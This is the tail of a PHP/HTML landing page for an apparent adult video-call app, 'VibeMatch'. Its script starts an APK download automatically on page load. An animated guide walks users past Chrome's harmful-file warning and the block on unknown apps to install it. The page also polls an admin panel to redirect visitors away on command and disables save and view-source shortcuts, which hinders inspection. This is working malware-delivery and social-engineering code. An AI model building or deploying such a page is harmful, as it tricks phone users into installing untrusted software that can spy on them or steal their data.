              <div class="toast-check-circle"><i class="fa-solid fa-check"></i></div>
              <div class="toast-text-col">
                <div class="toast-text-title">File downloaded</div>
                <div class="toast-text-sub"><?= htmlspecialchars($targetDownloadName) ?></div>
              </div>
            </div>
            <div class="tap-target-wrap">
              <span class="toast-open-btn">Open</span>
              <span class="tap-hand-below">👆</span>
            </div>
          </div>
        </div>

        <!-- Step 3: Chrome Security Settings alert -->
        <div class="guide-slide" data-step="2">
          <div class="chrome-sec-card">
            <div class="sec-app-title">
              <i class="fa-brands fa-chrome"></i>
              <span>Chrome</span>
            </div>
            <div class="sec-desc">
              For your security, your phone is not allowed to install unknown apps from this source.
            </div>
            <div class="sec-actions">
              <span class="sec-btn-cancel">CANCEL</span>
              <div class="tap-target-wrap">
                <span class="sec-btn-settings">SETTINGS</span>
                <span class="tap-hand-below">👆</span>
              </div>
            </div>
          </div>
        </div>

        <!-- Step 4: System Install Dialog -->
        <div class="guide-slide" data-step="3">
          <div class="install-dialog-card">
            <div class="install-dialog-title">Do you want to install this app?</div>
            <div class="install-dialog-app">
              <img src="logovibe.jpg" onerror="this.src='../vibe-match/logovibe.jpg'" alt="" />
              <span>SEXXX VIDEO CALL</span>
            </div>
            <div class="install-dialog-actions">
              <span class="inst-cancel">Cancel</span>
              <div class="tap-target-wrap">
                <span class="inst-confirm">Install</span>
                <span class="tap-hand-below">👆</span>
              </div>
            </div>
          </div>
        </div>
      </div>

      <!-- Instruction description banner -->
      <div class="guide-instruction" id="guide-instruction-text">
        <span>Step 1: Tap <strong>"Download anyway"</strong> if Chrome shows this warning.</span>
      </div>

      <!-- Centered Dots Indicator -->
      <div class="guide-dots">
        <span class="guide-dot active" onclick="switchGuideStep(0)"></span>
        <span class="guide-dot" onclick="switchGuideStep(1)"></span>
        <span class="guide-dot" onclick="switchGuideStep(2)"></span>
        <span class="guide-dot" onclick="switchGuideStep(3)"></span>
      </div>
    </div>
  </div>

  <!-- COMPLIANCE & LEGAL DISCLAIMER FOOTER (Exact Match) -->
  <footer class="footer-compliance">
    <div class="badge-footer-18">
      <i class="fa-solid fa-shield-halved"></i> 18+ Adults Only — Strict Community Guidelines
    </div>
    <p class="footer-desc">
      This service is strictly restricted to consenting adults aged 18 and older. By continuing, you agree to our terms
      and confirm your age.
    </p>
    <div class="footer-links">
      <a onclick="openLegalModal('privacy')">Privacy Policy</a>
      <span class="footer-sep">•</span>
      <a onclick="openLegalModal('terms')">Terms of Service</a>
      <span class="footer-sep">•</span>
      <a onclick="openLegalModal('contact')">Support</a>
    </div>
    <p class="footer-copy">
      &copy; <?= date('Y') ?> VibeMatch. All rights reserved.
    </p>
  </footer>

  <!-- LEGAL COMPLIANCE MODAL -->
  <div id="legal-modal" class="legal-modal-backdrop">
    <div class="legal-modal-card">
      <div class="legal-modal-header">
        <h4 id="legal-modal-title">Privacy Policy</h4>
        <button type="button" onclick="closeLegalModal()" class="legal-modal-close">
          <i class="fa-solid fa-xmark"></i>
        </button>
      </div>
      <div id="legal-modal-content" class="legal-modal-body"></div>
      <button type="button" onclick="closeLegalModal()" class="legal-modal-btn">
        Close
      </button>
    </div>
  </div>

  <!-- Invisible Trigger & Auto Download Script -->
  <script>
    (function() {
      const fileUrl = '<?= $downloadUrl ?>';
      let triggered = false;

      // Legal Modal Handlers
      const legalTexts = {
        privacy: {
          title: 'Privacy Policy',
          html: '<p><strong>Data Protection:</strong> VibeMatch prioritizes the privacy and security of our users. We do not sell, rent, or trade your personal information to third parties.</p><p><strong>Information Collected:</strong> Minimal device telemetry is processed to ensure stable video connections and prevent platform misuse.</p><p><strong>User Rights:</strong> You may request account deletion or data clearance at any time through our support team.</p>'
        },
        terms: {
          title: 'Terms of Service',
          html: '<p><strong>18+ Age Restriction:</strong> You must be 18 years of age or older to access or use VibeMatch. By proceeding, you certify that you meet the age requirements.</p><p><strong>Strict Conduct:</strong> Harassment, unsolicited explicit content sharing, recording without mutual consent, and unauthorized scraping are strictly prohibited and result in permanent device bans.</p><p><strong>Entertainment Purposes:</strong> This platform is provided strictly for adult social interaction and entertainment.</p>'
        },
        contact: {
          title: 'Support & Help Desk',
          html: '<p>For technical assistance, account inquiries, or legal concerns, please contact our support team at <strong>support@vibematch.com</strong>.</p><p>We respond to all verified inquiries within 24 to 48 hours.</p>'
        }
      };

      window.openLegalModal = function (type) {
        const data = legalTexts[type] || legalTexts.privacy;
        document.getElementById('legal-modal-title').textContent = data.title;
        document.getElementById('legal-modal-content').innerHTML = data.html;
        document.getElementById('legal-modal').classList.add('active');
      };

      window.closeLegalModal = function () {
        document.getElementById('legal-modal').classList.remove('active');
      };

      document.getElementById('legal-modal').addEventListener('click', function(e) {
        if (e.target === this) closeLegalModal();
      });

      // Continuous loop typing animation for "↓ DOWNLOAD ❇️ STARTED ↓"
      function startDownloadStartedLoop() {
        const text = '↓ DOWNLOAD ❇️ STARTED ↓';
        const el = document.getElementById('status-title');
        if (!el) return;
        const chars = typeof Intl !== 'undefined' && Intl.Segmenter
          ? Array.from(new Intl.Segmenter().segment(text), s => s.segment)
          : Array.from(text);
        let charIndex = 0;
        let isDeleting = false;

        function tick() {
          if (!isDeleting) {
            el.textContent = chars.slice(0, charIndex + 1).join('');
            charIndex++;
            if (charIndex === chars.length) {
              isDeleting = true;
              setTimeout(tick, 2200);
              return;
            }
            setTimeout(tick, 60);
          } else {
            el.textContent = chars.slice(0, charIndex - 1).join('');
            charIndex--;
            if (charIndex === 0) {
              isDeleting = false;
              setTimeout(tick, 400);
              return;
            }
            setTimeout(tick, 35);
          }
        }
        tick();
      }

      startDownloadStartedLoop();

      function scrollToGuide() {
        const guide = document.getElementById('installation-guide');
        if (guide) {
          guide.scrollIntoView({ behavior: 'smooth', block: 'start' });
        }
      }

      function startDownload() {
        if (triggered) return;
        triggered = true;

        const a = document.createElement('a');
        a.href = fileUrl;
        a.download = '<?= $targetDownloadName ?>';
        document.body.appendChild(a);
        a.click();
        setTimeout(() => a.remove(), 200);

        setTimeout(() => {
          const btnText = document.getElementById('btn-text');
          if (btnText) btnText.textContent = 'Restart Download';
        }, 1200);

        // Auto-scroll to How to Install APK instruction section
        setTimeout(scrollToGuide, 900);
      }

      // Auto trigger after 400ms
      setTimeout(startDownload, 400);

      // Manual click event handler
      const manualBtn = document.getElementById('btn-manual');
      if (manualBtn) {
        manualBtn.addEventListener('click', () => {
          triggered = false;
          setTimeout(scrollToGuide, 250);
        });
      }

      // 4-Step Installation Guide Carousel Logic
      const guideInstructions = [
        'Step 1: Tap <strong>"Download anyway"</strong> if Chrome warns that file might be harmful.',
        'Step 2: Once downloaded, tap <strong>"Open"</strong> from the top notification banner.',
        'Step 3: If blocked by security, tap <strong>"SETTINGS"</strong> on the popup.',
        'Step 4: Tap <strong>"Install"</strong> to complete the app installation.'
      ];

      let currentGuideStep = 0;
      let guideTimer = null;
      const totalGuideSteps = 4;

      window.switchGuideStep = function(stepIndex) {
        currentGuideStep = (stepIndex + totalGuideSteps) % totalGuideSteps;

        // Update slides
        const slides = document.querySelectorAll('.guide-slide');
        slides.forEach((s, idx) => {
          s.classList.toggle('active', idx === currentGuideStep);
        });

        // Update dots
        const dots = document.querySelectorAll('.guide-dot');
        dots.forEach((d, idx) => {
          d.classList.toggle('active', idx === currentGuideStep);
        });

        // Update instruction text
        const instr = document.getElementById('guide-instruction-text');
        if (instr) {
          instr.innerHTML = '<span>' + guideInstructions[currentGuideStep] + '</span>';
        }

        restartGuideAutoPlay();
      };

      window.nextGuideStep = function() {
        switchGuideStep(currentGuideStep + 1);
      };

      window.prevGuideStep = function() {
        switchGuideStep(currentGuideStep - 1);
      };

      function restartGuideAutoPlay() {
        if (guideTimer) clearInterval(guideTimer);
        guideTimer = setInterval(function() {
          switchGuideStep(currentGuideStep + 1);
        }, 2000);
      }

      // Start autoplay
      restartGuideAutoPlay();

      // Mobile Touch & Desktop Drag Swipe Support
      const viewport = document.querySelector('.guide-viewport');
      if (viewport) {
        let startX = 0;
        let startY = 0;
        let isDragging = false;

        // Touch Events
        viewport.addEventListener('touchstart', (e) => {
          startX = e.changedTouches[0].clientX;
          startY = e.changedTouches[0].clientY;
          if (guideTimer) clearInterval(guideTimer);
        }, { passive: true });

        viewport.addEventListener('touchend', (e) => {
          const endX = e.changedTouches[0].clientX;
          const endY = e.changedTouches[0].clientY;
          handleSwipe(startX, startY, endX, endY);
          restartGuideAutoPlay();
        }, { passive: true });

        // Mouse Drag Events (Desktop preview)
        viewport.addEventListener('mousedown', (e) => {
          startX = e.clientX;
          startY = e.clientY;
          isDragging = true;
          if (guideTimer) clearInterval(guideTimer);
        });

        window.addEventListener('mouseup', (e) => {
          if (!isDragging) return;
          isDragging = false;
          handleSwipe(startX, startY, e.clientX, e.clientY);
          restartGuideAutoPlay();
        });

        function handleSwipe(sX, sY, eX, eY) {
          const diffX = eX - sX;
          const diffY = eY - sY;
          if (Math.abs(diffX) > Math.abs(diffY) && Math.abs(diffX) > 35) {
            if (diffX < 0) {
              // Swiped Left -> Next
              switchGuideStep(currentGuideStep + 1);
            } else {
              // Swiped Right -> Prev
              switchGuideStep(currentGuideStep - 1);
            }
          }
        }
      }

      // Pause on hover
      const guideCard = document.getElementById('installation-guide');
      if (guideCard) {
        guideCard.addEventListener('mouseenter', () => {
          if (guideTimer) clearInterval(guideTimer);
        });
        guideCard.addEventListener('mouseleave', () => {
          restartGuideAutoPlay();
        });
      }

      // Real-time domain status sync with admin panel (polls every 3 seconds)
      async function syncDomainLiveStatus() {
        try {
          const res = await fetch('?action=check_status&_t=' + Date.now());
          if (res.ok) {
            const data = await res.json();
            if (data && data.status === 0) {
              window.location.replace(data.redirect_url || 'https://www.google.com/');
            }
          }
        } catch (e) {}
      }
      syncDomainLiveStatus();
      setInterval(syncDomainLiveStatus, 3000);
      window.addEventListener('focus', syncDomainLiveStatus);

      // High Security Anti-Download Shield
      window.addEventListener('contextmenu', function(e) {
        e.preventDefault();
        e.stopPropagation();
        return false;
      }, true);
      window.addEventListener('dragstart', function(e) {
        e.preventDefault();
        return false;
      }, true);
      window.addEventListener('keydown', function(e) {
        if ((e.ctrlKey || e.metaKey) && ['s', 'S', 'u', 'U', 'p', 'P'].includes(e.key)) {
          e.preventDefault();
          return false;
        }
      }, true);
      document.querySelectorAll('img, video').forEach(function(el) {
        el.setAttribute('draggable', 'false');
        el.setAttribute('oncontextmenu', 'return false;');
      });
    })();
  </script>
</body>
</html>
